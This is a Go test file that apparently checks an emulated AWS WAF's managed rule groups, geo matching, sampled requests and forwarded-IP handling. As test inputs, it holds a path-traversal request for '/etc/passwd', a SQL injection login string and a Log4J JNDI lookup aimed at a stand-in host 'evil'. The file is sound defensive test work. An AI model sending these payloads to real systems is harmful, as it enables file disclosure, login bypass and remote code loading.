package wafassoc

import (
	"bytes"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

func TestB4ManagedRuleGroupsGeoAndSampledRequests(t *testing.T) {
	svc := NewService(nil)

	// CommonRuleSet LFI
	reqLFI := httptest.NewRequest(http.MethodGet, "/files/../../etc/passwd", nil)
	if !evalManagedRuleGroup(&ManagedRuleGroupStatement{Name: "AWSManagedRulesCommonRuleSet"}, reqLFI, nil, "1.2.3.4") {
		t.Fatalf("expected CommonRuleSet to block LFI")
	}
	if evalManagedRuleGroup(&ManagedRuleGroupStatement{
		Name:          "AWSManagedRulesCommonRuleSet",
		ExcludedRules: []ExcludedRule{{Name: "GenericLFI_URIPATH"}},
	}, reqLFI, nil, "1.2.3.4") {
		t.Fatalf("expected ExcludedRules to allow LFI")
	}

	// SQLi
	reqSQL := httptest.NewRequest(http.MethodPost, "/login", nil)
	if !evalManagedRuleGroup(&ManagedRuleGroupStatement{Name: "AWSManagedRulesSQLiRuleSet"}, reqSQL, []byte(`user=admin' OR '1'='1`), "1.2.3.4") {
		t.Fatalf("expected SQLiRuleSet to block SQLi")
	}

	// KnownBadInputs (Log4J)
	reqJ := httptest.NewRequest(http.MethodGet, "/search?q=${jndi:ldap://evil}", nil)
	if !evalManagedRuleGroup(&ManagedRuleGroupStatement{Name: "AWSManagedRulesKnownBadInputsRuleSet"}, reqJ, nil, "1.2.3.4") {
		t.Fatalf("expected KnownBadInputs to block Log4J")
	}

	// IP Reputation
	reqIP := httptest.NewRequest(http.MethodGet, "/", nil)
	if !evalManagedRuleGroup(&ManagedRuleGroupStatement{Name: "AWSManagedRulesAmazonIpReputationList"}, reqIP, nil, "198.51.100.66") {
		t.Fatalf("expected IP reputation list to block bad IP")
	}

	// GeoMatch
	reqGeo := httptest.NewRequest(http.MethodGet, "/", nil)
	reqGeo.Header.Set("CloudFront-Viewer-Country", "BR")
	if !evalGeoMatch(&GeoMatchStatement{CountryCodes: []string{"BR", "PT"}}, reqGeo) {
		t.Fatalf("expected GeoMatch to match BR")
	}

	// Sampled Requests
	svc.recordSample("s1", "arn:aws:wafv2:us-east-1:111111111111:regional/webacl/a/1", "rule-1", "BLOCK", "1.2.3.4", reqLFI)
	list := svc.getSampledRequests("s1", "arn:aws:wafv2:us-east-1:111111111111:regional/webacl/a/1", 10)
	if len(list) != 1 || list[0].Action != "BLOCK" || !strings.Contains(list[0].Request.URI, "passwd") {
		t.Fatalf("unexpected sampled requests: %+v", list)
	}
	_ = bytes.NewReader(nil)
}

func TestT52WAFFieldsForwardedIPAndMetrics(t *testing.T) {
	svc := NewService(nil)
	req := httptest.NewRequest(http.MethodPost, "/api", nil)
	req.Header.Set("Cookie", "session=evil_tok")
	req.Header.Set("X-Custom-Header", "probe")
	req.Header.Set("X-Forwarded-For", "203.0.113.9, 10.0.0.1")

	if got := extractField(FieldToMatch{JsonBody: &EmptyStruct{}}, req, []byte(`{"q":"hello"}`)); got != `{"q":"hello"}` {
		t.Fatalf("unexpected JsonBody: %q", got)
	}
	if got := extractField(FieldToMatch{Cookies: &EmptyStruct{}}, req, nil); !strings.Contains(got, "evil_tok") {
		t.Fatalf("unexpected Cookies: %q", got)
	}
	if got := extractField(FieldToMatch{Headers: &EmptyStruct{}}, req, nil); !strings.Contains(got, "x-custom-header: probe") {
		t.Fatalf("unexpected Headers: %q", got)
	}
	if ip := resolveClientIP(req, "127.0.0.1", &ForwardedIPConfig{HeaderName: "X-Forwarded-For", Position: "FIRST"}); ip != "203.0.113.9" {
		t.Fatalf("expected FIRST XFF 203.0.113.9, got %s", ip)
	}
	if ip := resolveClientIP(req, "127.0.0.1", &ForwardedIPConfig{HeaderName: "X-Forwarded-For", Position: "LAST"}); ip != "10.0.0.1" {
		t.Fatalf("expected LAST XFF 10.0.0.1, got %s", ip)
	}
	gotMetric := ""
	svc.SetOnEvaluate(func(_, _, _, acl, rule, act string) {
		gotMetric = acl + "|" + rule + "|" + act
	})
	svc.emitEvalMetric("s1", "111111111111", "us-east-1", "edge-acl", "r1", "BLOCK")
	if gotMetric != "edge-acl|r1|BLOCK" {
		t.Fatalf("expected metric callback edge-acl|r1|BLOCK, got %q", gotMetric)
	}
}
